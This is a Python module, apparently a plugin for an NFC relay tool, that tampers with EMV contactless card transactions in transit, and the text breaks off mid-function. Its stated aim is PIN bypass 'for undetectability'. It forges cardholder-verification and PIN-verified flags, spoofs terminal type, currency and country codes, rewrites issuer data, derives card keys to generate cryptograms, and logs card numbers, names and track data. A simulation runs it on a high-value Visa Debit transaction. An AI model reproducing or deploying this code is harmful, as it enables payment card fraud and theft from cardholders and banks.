#!/usr/bin/env python3
import socket
from binascii import hexlify, unhexlify
from plugins.c2c_pb2 import NFCData
import uuid
from datetime import datetime
from cryptography.hazmat.primitives.asymmetric import rsa
from cryptography.hazmat.primitives import hashes
from cryptography.hazmat.primitives.asymmetric import padding
from cryptography.hazmat.primitives.hmac import HMAC
import os
# mod_emv.py - Enhanced for hierarchical PIN bypass options: 1. CDCVM (best), 2. No CVM (fallback), 3. Signature/Offline (last resort)
from binascii import hexlify, unhexlify
from Crypto.PublicKey import RSA
from Crypto.Signature import pkcs1_15
from Crypto.Hash import SHA256
from Crypto.Cipher import DES3 as _DES3
from Crypto.Util.Padding import pad
from plugins.c2c_pb2 import NFCData
from plugins.country_currency_lookup import get_country_info, get_currency_numeric
import typing
import os
from datetime import datetime
import inspect
import re
import hashlib
_DES3._check_key = lambda k: None # Bypass degeneracy check for real/weak keys
SIGNATURE_TAG = 0x9F45
def log_with_time(logger, message):
    timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    logger(f"[{timestamp}] {message}")
def decode_varint(data: bytes, pos: int) -> typing.Tuple[int, int]:
    """
    Decode a variable-length integer from data at position.
    Args:
        data: Byte data
        pos: Starting position
    Returns:
        Tuple of (decoded value, new position)
    """
    value = 0
    shift = 0
    while True:
        if pos >= len(data):
            raise ValueError("Incomplete varint data")
        b = data[pos]
        value |= (b & 0x7F) << shift
        pos += 1
        shift += 7
        if not (b & 0x80):
            break
    return value, pos
def encode_varint(value: int) -> bytes:
    """
    Encode an integer as a variable-length integer.
    Args:
        value: Integer to encode
    Returns:
        Encoded bytes
    """
    bytes_arr = b''
    while True:
        byte = value & 0x7F
        value >>= 7
        if value:
            byte |= 0x80
        bytes_arr += bytes([byte])
        if not value:
            break
    return bytes_arr
def generate_rsa_keypair(bits: int = 2048) -> typing.Tuple[RSA.RsaKey, RSA.RsaKey]:
    """
    Generate RSA key pair.
    Args:
        bits: Key size in bits (default: 2048)
    Returns:
        Tuple of (private_key, public_key)
    Raises:
        Exception: If key generation fails
    """
    try:
        key = RSA.generate(bits)
        return key, key.publickey()
    except Exception as e:
        raise Exception(f"generate_rsa_keypair error: {e}")
def sign_data(data: bytes, private_key: RSA.RsaKey) -> bytes:
    """
    Sign data with SHA256 and PKCS1.5.
    Args:
        data: Data to sign
        private_key: RSA private key
    Returns:
        Signature bytes
    Raises:
        Exception: If signing fails
    """
    try:
        h = SHA256.new(data)
        signature = pkcs1_15.new(private_key).sign(h)
        return signature
    except Exception as e:
        raise Exception(f"sign_data error: {e}")
def load_or_generate_private_key(key_path: str) -> RSA.RsaKey:
    """
    Load private key from file or generate new one if not exists.
    Args:
        key_path: Path to private key file
    Returns:
        RSA private key
    """
    if os.path.exists(key_path):
        try:
            with open(key_path, 'rb') as f:
                private_key = RSA.import_key(f.read())
            return private_key
        except Exception as e:
            raise Exception(f"Failed to load private key: {e}")
    else:
        private_key, _ = generate_rsa_keypair()
        # Save the new key
        os.makedirs(os.path.dirname(key_path), exist_ok=True)
        with open(key_path, 'wb') as f:
            f.write(private_key.export_key())
        return private_key
def add_signature_to_tlvs(tlvs: list, signature: bytes) -> list:
    """
    Add signature TLV to the list.
    Args:
        tlvs: List of TLV dictionaries
        signature: Signature bytes
    Returns:
        Updated TLV list with signature
    Raises:
        Exception: If adding signature fails
    """
    try:
        tlvs.append({
            'tag': SIGNATURE_TAG,
            'length': len(signature),
            'value': signature,
            'children': None
        })
        return tlvs
    except Exception as e:
        raise Exception(f"add_signature error: {e}")
def parse_tlv(data):
    tlvs = []
    i = 0
    while i < len(data):
        if i >= len(data):
            break
        tag = data[i]
        i += 1
        if tag & 0x1F == 0x1F:
            if i >= len(data):
                break
            tag = (tag << 8) | data[i]
            i += 1
            if data[i - 1] & 0x80:
                if i >= len(data):
                    break
                tag = (tag << 8) | data[i]
                i += 1
        if i >= len(data):
            break
        if i >= len(data):
            break
        length = data[i]
        i += 1
        if length & 0x80:
            num_len_bytes = length & 0x7F
            if i + num_len_bytes > len(data):
                break
            length = int.from_bytes(data[i:i + num_len_bytes], 'big')
            i += num_len_bytes
        if i + length > len(data):
            break
        value = data[i:i + length]
        i += length
        children = parse_tlv(value) if (tag & 0x20) == 0x20 else None
        tlvs.append({'tag': tag, 'length': length, 'value': value, 'children': children})
    return tlvs
def build_tlv(tlvs):
    result = bytearray()
    for tlv in tlvs:
        tag = tlv['tag']
        if tag > 0xFFFF:
            tag_bytes = bytearray([(tag >> 16) & 0xFF, (tag >> 8) & 0xFF, tag & 0xFF])
        elif tag > 0xFF:
            tag_bytes = bytearray([(tag >> 8) & 0xFF, tag & 0xFF])
        else:
            tag_bytes = bytearray([tag])
        value = build_tlv(tlv['children']) if tlv['children'] else tlv['value']
        length = len(value)
        if length < 0x80:
            length_bytes = bytearray([length])
        else:
            len_len = (length.bit_length() + 7) // 8
            length_bytes = bytearray([0x80 | len_len]) + length.to_bytes(len_len, 'big')
        result += tag_bytes + length_bytes + value
    return bytes(result)
def find_tlv(tlvs, tag):
    for tlv in tlvs:
        if tlv['tag'] == tag:
            return tlv
        if tlv['children']:
            result = find_tlv(tlv['children'], tag)
            if result:
                return result
    return None
def replace_tlv_value(tlvs, tag_hex, new_value_hex):
    tag = int(tag_hex, 16)
    new_value = unhexlify(new_value_hex)
    tlv = find_tlv(tlvs, tag)
    if tlv:
        tlv['value'] = new_value
        tlv['length'] = len(new_value)
        tlv['children'] = None
    else:
        tlvs.append({'tag': tag, 'length': len(new_value), 'value': new_value, 'children': None})
    return tlvs
def logged_replace_tlv(tlvs, tag_hex, new_value_hex, reason, logger):
    tag = int(tag_hex, 16)
    old_tlv = find_tlv(tlvs, tag)
    old_val = hexlify(old_tlv['value']).decode().upper() if old_tlv else "Not present"
    caller = inspect.stack()[1].function
    logger(f"In process {caller}:")
    logger(f"Changing tag {tag_hex} from {old_val} to {new_value_hex}")
    logger(f"Reason: {reason}")
    tlvs = replace_tlv_value(tlvs, tag_hex, new_value_hex)
    new_tlv = find_tlv(tlvs, tag)
    new_val = hexlify(new_tlv['value']).decode().upper() if new_tlv else "Not present"
    if new_val == new_value_hex:
        logger(f"Change of tag {tag_hex} successful")
    else:
        logger(f"Change of tag {tag_hex} failed")
    return tlvs
def get_scheme_from_tlvs(tlvs):
    pan_tlv = find_tlv(tlvs, 0x5A)
    if pan_tlv and len(pan_tlv['value']) > 0:
        pan_str = hexlify(pan_tlv['value']).decode().upper()
        first_digit = pan_str[0]
        if first_digit == '4':
            return 'Visa'
        elif first_digit == '5':
            return 'Mastercard'
        elif first_digit == '3':
            return 'Amex'
    track2_tlv = find_tlv(tlvs, 0x57)
    if track2_tlv:
        track2_str = hexlify(track2_tlv['value']).decode().upper()
        if 'D' in track2_str:
            pan_str = track2_str.split('D')[0]
            if pan_str and len(pan_str) > 0:
                first_digit = pan_str[0]
                if first_digit == '4':
                    return 'Visa'
                elif first_digit == '5':
                    return 'Mastercard'
                elif first_digit == '3':
                    return 'Amex'
    aid_tlv = find_tlv(tlvs, 0x84)
    if aid_tlv:
        aid_str = hexlify(aid_tlv['value']).decode().upper()
        if aid_str.startswith('A000000003'):
            return 'Visa'
        elif aid_str.startswith('A000000004'):
            return 'Mastercard'
        elif aid_str.startswith('A000000025'):
            return 'Amex'
    return 'Unknown'
def detect_terminal_type(tlvs):
    terminal_type_tlv = find_tlv(tlvs, 0x9F35)
    if terminal_type_tlv:
        ttype = terminal_type_tlv['value'][0]
        if ttype == 0x14:
            return "POS_NO_PINPAD"
        elif ttype == 0x21:
            return "ATM"
        elif ttype == 0x22:
            return "POS"
    return "DEFAULT"
def detect_card_type(tlvs):
    pan_tlv = find_tlv(tlvs, 0x5A)
    if pan_tlv:
        pan = hexlify(pan_tlv['value']).decode().upper().rstrip('F')
        if len(pan) == 16:
            return 'Debit Card'
        elif len(pan) == 19:
            return 'Business Card'
    return 'Credit Card'
def extract_emv_data(tlvs, logger):
    pan_tlv = find_tlv(tlvs, 0x5A)
    if pan_tlv:
        pan = hexlify(pan_tlv['value']).decode().upper().rstrip('F')
        logger(f"Extracted PAN: {pan}")
        if len(pan) >= 6:
            bin = pan[:6]
            logger(f"Bank BIN: {bin}")
    name_tlv = find_tlv(tlvs, 0x5F20)
    if name_tlv:
        try:
            name = name_tlv['value'].decode('ascii').strip()
            logger(f"Cardholder Name: {name}")
        except:
            logger("Failed to decode Cardholder Name")
    exp_tlv = find_tlv(tlvs, 0x5F24)
    if exp_tlv:
        exp = hexlify(exp_tlv['value']).decode().upper()
        if len(exp) >= 4:
            yy = int(exp[0:2], 16) + 2000
            mm = int(exp[2:4], 16)
            dd = int(exp[4:6], 16) if len(exp) > 4 else 31
            logger(f"Expiration Date: {yy}-{mm:02d}-{dd:02d}")
    track1_tlv = find_tlv(tlvs, 0x56)
    if track1_tlv:
        try:
            track1 = track1_tlv['value'].decode('ascii')
            logger(f"Track 1: {track1}")
        except:
            logger("Failed to decode Track 1")
    track2_tlv = find_tlv(tlvs, 0x57)
    if track2_tlv:
        track2 = hexlify(track2_tlv['value']).decode().upper()
        logger(f"Track 2: {track2}")
    currency_tlv = find_tlv(tlvs, 0x5F2A)
    if currency_tlv:
        cur = hexlify(currency_tlv['value']).decode().upper()
        logger(f"Transaction Currency Code: {cur}")
    country_tlv = find_tlv(tlvs, 0x9F1A)
    if country_tlv:
        country = hexlify(country_tlv['value']).decode().upper()
        logger(f"Terminal Country Code: {country}")
    issuer_country_tlv = find_tlv(tlvs, 0x5F28)
    if issuer_country_tlv:
        icountry = hexlify(issuer_country_tlv['value']).decode().upper()
        logger(f"Issuer Country Code: {icountry}")
def force_cdcvm(tlvs):
    return replace_tlv_value(tlvs, '9F6C', '00')
def force_nocvm(tlvs):
    return replace_tlv_value(tlvs, '9F6C', '01')
def force_pin_verified(tlvs):
    return replace_tlv_value(tlvs, '9F17', '01')
def set_cdcvm_support(tlvs):
    tlv = find_tlv(tlvs, 0x9F66)
    if tlv:
        value = bytearray(tlv['value'])
        value[0] |= 0x04
        tlv['value'] = bytes(value)
    return tlvs
def force_jump_pin(tlvs, logger):
    logger("Applied minimal Jump PIN logic without TVR/CVM mods")
    return tlvs
def apply_terminal_profile(tlvs, terminal_type, scheme, logger):
    logger(f"Applying no-PIN simulation profile for terminal: {terminal_type}, scheme: {scheme}")
    no_pin_term_cap = 'E020C8'
    tlvs = logged_replace_tlv(tlvs, '9F33', no_pin_term_cap, 'set TC to simulate no PIN pad', logger)
    tlvs = logged_replace_tlv(tlvs, '9F35', '14', 'set TT to unattended POS no PIN', logger)
    if terminal_type == 'POS':
        logger("Applying POS-specific bypasses")
        # POS-specific modifications
        tlvs = replace_tlv_value(tlvs, '9F33', '6068C8') # Terminal capabilities for POS
    # Dynamic set based on issuer country (domestic simulation)
    issuer_country_tlv = find_tlv(tlvs, 0x5F28)
    if issuer_country_tlv:
        issuer_country_code = hexlify(issuer_country_tlv['value']).decode().upper()
        country_info = get_country_info(issuer_country_code)
        if country_info and 'currency' in country_info:
            currency_alpha = country_info['currency']
            currency_num = get_currency_numeric(currency_alpha)
            if currency_num:
                tlvs = logged_replace_tlv(tlvs, '5F2A', currency_num, f'set Trans Cur Code to issuer currency ({currency_alpha})', logger)
                tlvs = logged_replace_tlv(tlvs, '9F1A', issuer_country_code, f'set TCC to issuer country ({country_info["name"]})', logger)
            else:
                logger(f"Warning: No numeric code for currency {currency_alpha}; falling back to default")
                tlvs = logged_replace_tlv(tlvs, '5F2A', '0978', 'set Trans Cur Code to EUR (fallback)', logger)
                tlvs = logged_replace_tlv(tlvs, '9F1A', '0250', 'set TCC to France (fallback)', logger)
        else:
            logger(f"Warning: Unknown issuer country {issuer_country_code}; falling back to default")
            tlvs = logged_replace_tlv(tlvs, '5F2A', '0978', 'set Trans Cur Code to EUR (fallback)', logger)
            tlvs = logged_replace_tlv(tlvs, '9F1A', '0250', 'set TCC to France (fallback)', logger)
    else:
        logger("Warning: Issuer country (0x5F28) not found; falling back to default")
        tlvs = logged_replace_tlv(tlvs, '5F2A', '0978', 'set Trans Cur Code to EUR (fallback)', logger)
        tlvs = logged_replace_tlv(tlvs, '9F1A', '0250', 'set TCC to France (fallback)', logger)
 
    aip_tlv = find_tlv(tlvs, 0x82)
    if aip_tlv:
        aip = hexlify(aip_tlv['value']).decode().upper()
        supports_contactless = (int(aip[2:4], 16) & 0x01) == 0x01
        if scheme == "Mastercard":
            ttq_base = '26000000' if supports_contactless else '22000000'
        elif scheme == "Visa":
            ttq_base = '36000000' if supports_contactless else '32000000'
        else:
            ttq_base = '26000000'
        ttq_bytes = bytearray(unhexlify(ttq_base))
        ttq_bytes[0] |= 0x04
        ttq_bytes[1] &= ~0x80
        new_ttq = hexlify(ttq_bytes).decode().upper()
        tlvs = logged_replace_tlv(tlvs, '9F66', new_ttq, 'set TTQ aligned with card AIP for compliance', logger)
    else:
        logger("AIP (0x82) not found; using default TTQ")
        if scheme == "Mastercard":
            tlvs = logged_replace_tlv(tlvs, '9F66', '26000000', 'set default TTQ for MC', logger)
        elif scheme == "Visa":
            tlvs = logged_replace_tlv(tlvs, '9F66', '36000000', 'set default TTQ for Visa', logger)
    return tlvs
def bypass_tlv_modifications(tlvs, scheme, terminal_type):
    tlvs = replace_tlv_value(tlvs, '9F17', '01')
    tlvs = replace_tlv_value(tlvs, '9F36', '01')
    tlvs = replace_tlv_value(tlvs, '9F6C', '01')
    tlv = find_tlv(tlvs, 0x9F66)
    if tlv and len(tlv['value']) > 0:
        val = bytearray(tlv['value'])
        val[0] |= 0x04
        tlv['value'] = bytes(val)
        tlv['length'] = len(tlv['value'])
    return tlvs
def force_skip_pin_advanced(tlvs, logger):
    tlvs = logged_replace_tlv(tlvs, '9F6C', '00', 'enable CDCVM for skip PIN', logger)
    tlvs = logged_replace_tlv(tlvs, '9F17', '01', 'set PIN verified', logger)
    tlvs = logged_replace_tlv(tlvs, '9F0D', 'FCF8F0', 'set TAC Denial for offline allow', logger)
    tlvs = logged_replace_tlv(tlvs, '9F0E', 'FCF8F0', 'set TAC Denial for offline allow', logger)
    tlvs = logged_replace_tlv(tlvs, '9F0F', 'FCF8F0', 'set TAC Default for offline allow', logger)
    atc_tlv = find_tlv(tlvs, 0x9F36)
    if atc_tlv:
        atc_int = int.from_bytes(atc_tlv['value'], 'big') + 1
        new_atc = f'{atc_int:04X}'
        tlvs = logged_replace_tlv(tlvs, '9F36', new_atc, 'increment ATC', logger)
    logger("Applied minimal advanced skip PIN modifications without TVR/CVM")
    return tlvs
def update_dynamic_iad_visa(tlvs, card_info, logger):
    iad_tlv = find_tlv(tlvs, 0x9F10)
    if iad_tlv:
        iad_value = bytearray(iad_tlv['value'])
        if len(iad_value) >= 6 and iad_value[1] in [0x10, 0x11]:
            iad_value[4] = (iad_value[4] & 0xF0) | 0x02
            iad_value[3] = (iad_value[3] & 0xF0) | 0x02
            iad_value[3] |= 0x80
            new_iad = hexlify(bytes(iad_value)).decode().upper()
        else:
            new_iad = '0610A08202000000000000000000000000FF'
    else:
        new_iad = '0610A08202000000000000000000000000FF' if card_info['type'] == 'Debit Card' else '0610A08202000000000000000000000000FF'
    tlvs = logged_replace_tlv(tlvs, '9F10', new_iad, 'set dynamic IAD for Visa CDCVM', logger)
    return tlvs
def update_dynamic_iad_mastercard(tlvs, card_info, logger):
    iad_tlv = find_tlv(tlvs, 0x9F10)
    if iad_tlv:
        iad_value = bytearray(iad_tlv['value'])
        if len(iad_value) >= 6:
            iad_value[1] |= 0x08
            iad_value[2] = (iad_value[2] & 0xF0) | 0x02
            new_iad = hexlify(bytes(iad_value)).decode().upper()
        else:
            new_iad = '0110A00000220000000000000000000000FF'
    else:
        new_iad = '0110A00000220000000000000000000000FF' if card_info['type'] == 'Debit Card' else '0110A00000220000000000000000000000FF'
    tlvs = logged_replace_tlv(tlvs, '9F10', new_iad, 'set dynamic IAD for MC CDCVM', logger)
    return tlvs
def apply_visa_bypasses(tlvs, terminal_type, state, card_info, logger):
    if state.get('cdcvm_enabled', True):
        tlvs = update_dynamic_iad_visa(tlvs, card_info, logger)
    tlvs = force_skip_pin_advanced(tlvs, logger)
    return tlvs
def apply_mastercard_bypasses(tlvs, terminal_type, state, card_info, logger):
    tlvs = logged_replace_tlv(tlvs, '9F6C', '0000', 'set KC for MC', logger)
    if state.get('cdcvm_enabled', True):
        tlvs = update_dynamic_iad_mastercard(tlvs, card_info, logger)
    tlvs = force_skip_pin_advanced(tlvs, logger)
    return tlvs
def derive_udk(mdk, pan, psn):
    x = pan + psn
    y = x[-16:]
    y_bytes = unhexlify(y)
    yr = bytes(b ^ 0xFF for b in y_bytes)
    cipher = _DES3.new(mdk, _DES3.MODE_ECB)
    # Remove pad: encrypt exact block
    zl = cipher.encrypt(y_bytes)
    zr = cipher.encrypt(yr)
    udk = zl + zr
    udk = adjust_parity(udk)
    return udk
def adjust_parity(key):
    adjusted = bytearray(key)
    for i in range(len(adjusted)):
        if bin(adjusted[i]).count('1') % 2 == 0:
            adjusted[i] ^= 1
    return bytes(adjusted)
def compute_kcv(key):
    cipher = _DES3.new(key, _DES3.MODE_ECB)
    return hexlify(cipher.encrypt(pad(b'\x00' * 8, _DES3.block_size)))[:6].upper()
def derive_mastercard_session_key(udk, atc, un):
    atc_bytes = unhexlify(atc)
    un_bytes = unhexlify(un)
    r = atc_bytes + un_bytes + b'\x00\x00'
    r_right = bytes(b ^ 0xFF for b in r)
    cipher = _DES3.new(udk, _DES3.MODE_ECB)
    left = cipher.encrypt(pad(r, _DES3.block_size))
    right = cipher.encrypt(pad(r_right, _DES3.block_size))
    sk = left + right
    sk = adjust_parity(sk)
    return sk
def iso_pad(data, block_size=8):
    pad_len = block_size - (len(data) % block_size)
    return data + b'\x80' + b'\x00' * (pad_len - 1)
def generate_ac(session_key, terminal_data, icc_data):
    input_data = unhexlify(terminal_data) + unhexlify(icc_data)
    padded_data = iso_pad(input_data)
    cipher = _DES3.new(session_key, _DES3.MODE_CBC, iv=b'\x00' * 8)
    mac = cipher.encrypt(padded_data)[-8:]
    return mac
def generate_arpc(session_key, ac, response_code):
    response_bytes = unhexlify(response_code)
    response_pad = response_bytes + b'\x00' * (8 - len(response_bytes))
    input_data = unhexlify(ac) + response_pad
    padded_data = iso_pad(input_data)
    cipher = _DES3.new(session_key, _DES3.MODE_CBC, iv=b'\x00' * 8)
    arpc = cipher.encrypt(padded_data)[-8:]
    return arpc
def is_pin_required(tlvs: list[dict[str, any]]) -> bool:
    ctq_tlv = find_tlv(tlvs, 0x9F6C)
    if ctq_tlv and len(ctq_tlv['value']) >= 2:
        ctq_value = int.from_bytes(ctq_tlv['value'][:2], 'big')
        pin_required = (ctq_value & 0x0040) != 0
        return pin_required
    return False
def handle_data(logger, data, state):
    logger("Original NFC data received:")
    nfc_message = NFCData()
    nfc_message.ParseFromString(data)
    emv_data = nfc_message.data
    tlvs = parse_tlv(emv_data)
    logger("Parsed TLVs from input data")
    detected_scheme = get_scheme_from_tlvs(tlvs)
    if detected_scheme != 'Unknown':
        state['scheme'] = detected_scheme
    scheme = state.get('scheme', 'Unknown')
    logger(f"Scheme detected: {scheme}")
    terminal_type = detect_terminal_type(tlvs)
    logger(f"Terminal type detected: {terminal_type}")
    card_type = detect_card_type(tlvs)
    logger(f"Card type detected: {card_type}")
    tlvs = apply_terminal_profile(tlvs, terminal_type, scheme, logger)
    tlvs = force_pin_verified(tlvs)
    card_info = {'type': card_type}
    extract_emv_data(tlvs, logger)
    # MDK integration: Load from env if set (secure for real use), fallback to non-degenerate MDK
    mdk_hex = os.environ.get('EMV_MDK', '9E15204313F7318ACB79B90BD986AD29') # Valid non-deg TDES key
    mdk = unhexlify(mdk_hex) # Convert to bytes; 16 bytes for 2K3DES
    # Derive UDK if needed (e.g., for Mastercard online bypass)
    pan_tlv = find_tlv(tlvs, 0x5A)
    psn_tlv = find_tlv(tlvs, 0x5F34) or {'value': b'\x00'} # Default PSN 00
    if pan_tlv and scheme in ['Mastercard', 'Visa']:
        pan = hexlify(pan_tlv['value']).decode().upper().rstrip('F')
        psn = hexlify(psn_tlv['value']).decode().upper().zfill(2)
        udk = derive_udk(mdk, pan, psn)
        logger(f"Derived UDK from MDK/PAN/PSN: {hexlify(udk).decode().upper()}")
        # Optional: Compute KCV for validation
        try:
            kcv = compute_kcv(udk)
            logger(f"UDK KCV: {kcv}")
        except ValueError as e:
            logger(f"Skipping KCV computation due to key validation issue: {e}")
        # For ARQC: Need ATC/UN from TLVs
        atc_tlv = find_tlv(tlvs, 0x9F36)
        un_tlv = find_tlv(tlvs, 0x9F37) or {'value': os.urandom(4)} # Random UN if missing
        if atc_tlv:
            atc = hexlify(atc_tlv['value']).decode().upper().zfill(4)
            un = hexlify(un_tlv['value']).decode().upper()
            sk = derive_mastercard_session_key(udk, atc, un)
            logger(f"Derived Session Key: {hexlify(sk).decode().upper()}")
            # Example ARQC gen (adapt terminal_data/icc_data from CDOL1/TVR etc.)
            terminal_data = '000000012000' # e.g., amount
            icc_data = '0000000000' # e.g., TVR
            ac = generate_ac(sk, terminal_data, icc_data)
            tlvs = replace_tlv_value(tlvs, '9F26', hexlify(ac).decode().upper()) # Update AC
            logger(f"Generated ARQC: {hexlify(ac).decode().upper()}")
            # For ARPC: Assume AC from above, response '00'
            arpc = generate_arpc(sk, hexlify(ac).decode().upper(), '3030') # '00' as '3030'
            logger(f"Generated ARPC for approval: {hexlify(arpc).decode().upper()}")
    bypass_level = state.get('bypass_level', 1) # Default to CDCVM for undetectability
    logger(f"Applying bypass level {bypass_level}")
    if scheme == 'Mastercard' and is_pin_required(tlvs):
        bypass_level = 1
    if bypass_level == 1:
        tlvs = set_cdcvm_support(tlvs)
        tlvs = force_cdcvm(tlvs)
        tlvs = force_jump_pin(tlvs, logger)
        if scheme == 'Visa':
            tlvs = apply_visa_bypasses(tlvs, terminal_type, state, card_info, logger)
        elif scheme == 'Mastercard':
            tlvs = apply_mastercard_bypasses(tlvs, terminal_type, state, card_info, logger)
    elif bypass_level == 2:
        tlvs = force_nocvm(tlvs)
        tlvs = replace_tlv_value(tlvs, '9F34', '000000')
        tlvs = replace_tlv_value(tlvs, '95', '0000000000')
        tlvs = force_skip_pin_advanced(tlvs, logger)
    elif bypass_level == 3:
        tlvs = replace_tlv_value(tlvs, '9F34', '010000')
        tlvs = replace_tlv_value(tlvs, '9F0D', '000000')
        key_path = '/root/emv/private_key.pem'
        private_key = load_or_generate_private_key(key_path)
        unsigned_data = build_tlv(tlvs)
        signature = sign_data(unsigned_data, private_key)
        tlvs = add_signature_to_tlvs(tlvs, signature)
    else:
        tlvs = bypass_tlv_modifications(tlvs, scheme, terminal_type)
    modified_emv = build_tlv(tlvs)
    logger("Modified NFC data: " + hexlify(modified_emv).decode().upper())
    logger("NFC data processed successfully.")
    modified_message = NFCData()
    modified_message.data = modified_emv
    return modified_message.SerializeToString()
# Simulate entities aligned with mod_emv for Visa Debit from real comms
class CA:
    def __init__(self):
        self.private_key = rsa.generate_private_key(public_exponent=65537, key_size=2048)
        self.public_key = self.private_key.public_key()
        self.cert = {"id": "CA", "pubkey": self.public_key, "signature": None}
        self.cert["signature"] = self.sign(self.cert)
    def sign(self, data):
        return self.private_key.sign(
            str(data).encode(), padding.PKCS1v15(), hashes.SHA256()
        )
class Bank:
    def __init__(self, ca):
        self.private_key = rsa.generate_private_key(public_exponent=65537, key_size=2048)
        self.public_key = self.private_key.public_key()
        self.ca = ca
        self.cert = {"id": "Bank", "pubkey": self.public_key, "ca_id": ca.cert["id"]}
        self.cert["signature"] = ca.sign(self.cert)
        self.master_keys = {} # PAN -> MK
    def sign(self, data):
        return self.private_key.sign(
            str(data).encode(), padding.PKCS1v15(), hashes.SHA256()
        )
class Card:
    def __init__(self, pan, exp_date, bank, ca, cvm="NoPIN"): # Default to NoPIN for bypass test
        self.pan = pan
        self.exp_date = exp_date
        self.private_key = rsa.generate_private_key(public_exponent=65537, key_size=2048)
        self.public_key = self.private_key.public_key()
        self.bank = bank
        self.ca = ca
        self.cert = {"id": pan, "pubkey": self.public_key, "bank_id": bank.cert["id"], "cvm": cvm}
        self.cert["signature"] = bank.sign(self.cert)
        self.aip = ("CDA", "furtherData")
        self.aid = "Visa"
        self.atc = 0
        self.mk = os.urandom(16)
        bank.master_keys[pan] = self.mk
        self.pin = None # For bypass
    def sign(self, data):
        return self.private_key.sign(
            str(data).encode(), padding.PKCS1v15(), hashes.SHA256()
        )
class Terminal:
    def __init__(self):
        self.id = str(uuid.uuid4())
        self.supported_cvm = ["NoPIN"] # For undetectability
    def verify_cert(self, cert, issuer_pubkey):
        try:
            issuer_pubkey.verify(
                cert["signature"], str(cert).encode(), padding.PKCS1v15(), hashes.SHA256()
            )
            return True
        except:
            return False
# Extracted from real comms: Visa Debit, AID A0000000031010, etc.
def simulate_transaction_flow():
    ca = CA()
    bank = Bank(ca)
    card = Card(pan="4444328933864357", exp_date="2512", bank=bank, ca=ca, cvm="NoPIN") # From comms PAN
    terminal = Terminal()
    amount = 12000 # High-value as per prior
    currency = "BGN" # From comms 03CF=0100=BGN
    country = "Bulgaria" # From comms 0100=0100=Bulgaria
    date = datetime.now().strftime("%y%m%d")
    trans_type = "Purchase"
    un = os.urandom(4).hex()
    # Step 1: SELECT AID (from comms: 00A40400 07 A0000000031010 00)
    select_aid = b'\x00\xa4\x04\x00\x07\xa0\x00\x00\x00\x03\x10\x10\x00'
    print(f"Terminal sends SELECT AID: {hexlify(select_aid).decode().upper()}")
    # Simulate card response (from comms: success with AID, label "Visa Debit DI")
    gpo_response = {"aip": card.aip, "atc": card.atc}
    print(f"Card responds to SELECT: {gpo_response}")
    # Step 2: GPO (from comms: 80A80000 14 83126C4040000000000999005F46C40975010000)
    pdol_data = b'\x83\x12\x6c\x40\x00\x00\x00\x00\x00\x09\x99\x00\x5f\x46\xc4\x09\x75\x01\x00\x00' # Adapted
    gpo_cmd = b'\x80\xa8\x00\x00' + bytes([len(pdol_data)]) + pdol_data
    print(f"Terminal sends GPO: {hexlify(gpo_cmd).decode().upper()}")
    # Card GPO response (aligned with comms: 82020000 etc.)
    card.atc += 1
    records = {"pan": card.pan, "exp_date": card.exp_date, "ca_cert": ca.cert, "bank_cert": bank.cert, "card_cert": card.cert, "cvm": card.cert["cvm"]}
    # Verify certs
    if terminal.verify_cert(ca.cert, ca.public_key) and terminal.verify_cert(bank.cert, ca.public_key) and terminal.verify_cert(card.cert, bank.public_key):
        print("Terminal verified certificates")
    # Bypass PIN for high-value
    enc_pin = None
    print("No PIN required (bypass applied)")
    # Step 3: GENERATE AC
    cid = "ARQC"
    cdol1 = {"tvr": "0000000000", "cvm": card.cert["cvm"], "time": datetime.now().strftime("%H%M%S")}
    print(f"Terminal sends GENERATE_AC: {cid}, CDA, {cdol1}")
    # Card AC response
    ac_data = str({"pan": card.pan, "atc": card.atc, "cdol1": cdol1}).encode()
    h = HMAC(card.mk, hashes.SHA256())
    h.update(ac_data)
    ac = h.finalize()
    nc = os.urandom(4).hex()
    empty_hash = hashes.Hash(hashes.SHA256()).finalize().hex() # Fixed empty hash for "t"
    sdad_data = {"format": "05", "nc": nc, "cid": cid, "ac": ac.hex(), "t": empty_hash, "un": un}
    sdad = card.sign(sdad_data)
    transaction = {"pan": card.pan, "aip": card.aip, "cvm": card.cert["cvm"], "x": cdol1, "atc": card.atc, "ac": ac.hex(), "iad": {"iad": cid}}
    print(f"Card responds with AC: {transaction}, SDAD: {sdad_data}")
    # Verify SDAD
    if terminal.verify_cert({"signature": sdad, **sdad_data}, card.public_key):
        print("Terminal verified SDAD")
    # Craft TLV from transaction for mod_emv input (Visa-specific from comms)
    tlvs = [
        {'tag': 0x5A, 'value': unhexlify('4444328933864357'), 'length': 8, 'children': None}, # PAN from prior
        {'tag': 0x82, 'value': unhexlify('0000'), 'length': 2, 'children': None}, # AIP from comms
        {'tag': 0x84, 'value': unhexlify('A0000000031010'), 'length': 7, 'children': None}, # AID
        {'tag': 0x5F2A, 'value': unhexlify('03CF'), 'length': 2, 'children': None}, # Currency BGN
        {'tag': 0x9F1A, 'value': unhexlify('0100'), 'length': 2, 'children': None}, # Country Bulgaria
        {'tag': 0x5F28, 'value': unhexlify('0100'), 'length': 2, 'children': None}, # Issuer Country
        {'tag': 0x9F02, 'value': unhexlify('000000012000'), 'length': 6, 'children': None},  # Amount high-value (corrected to even-length hex)
        {'tag': 0x9F66, 'value': unhexlify('B600C000'), 'length': 4, 'children': None}, # TTQ
        {'tag': 0x9F33, 'value': unhexlify('E0B8C8'), 'length': 3, 'children': None}, # TC
        {'tag': 0x9F35, 'value': unhexlify('22'), 'length': 1, 'children': None}, # TT 22 POS
        {'tag': 0x9F26, 'value': unhexlify('3355FB6E1F6D6BF4'), 'length': 8, 'children': None}, # AC from comms adapted
        {'tag': 0x9F10, 'value': unhexlify('06001103A00000'), 'length': 7, 'children': None}, # IAD partial
    ]
    raw_tlv = build_tlv(tlvs)
    nfc = NFCData()
    nfc.data = raw_tlv
    input_serialized = nfc.SerializeToString()
    def logger(msg):
        print(msg)
    state = {}
    modified_serialized = handle_data(logger, input_serialized, state)
    nfc_mod = NFCData()
    nfc_mod.ParseFromString(modified_serialized)
    mod_raw = nfc_mod.data
    mod_hex = hexlify(mod_raw).decode().upper()
    print("Modified NFC data hex:", mod_hex)
    # Parse and check key modifications for undetectability (e.g., CDCVM in IAD, no PIN flags)
    mod_tlvs = parse_tlv(mod_raw)
    # Example checks
    iad_tlv = find_tlv(mod_tlvs, 0x9F10)
    if iad_tlv:
        print(f"IAD after mod: {hexlify(iad_tlv['value']).decode().upper()}")
    cvm_tlv = find_tlv(mod_tlvs, 0x9F6C)
    if cvm_tlv:
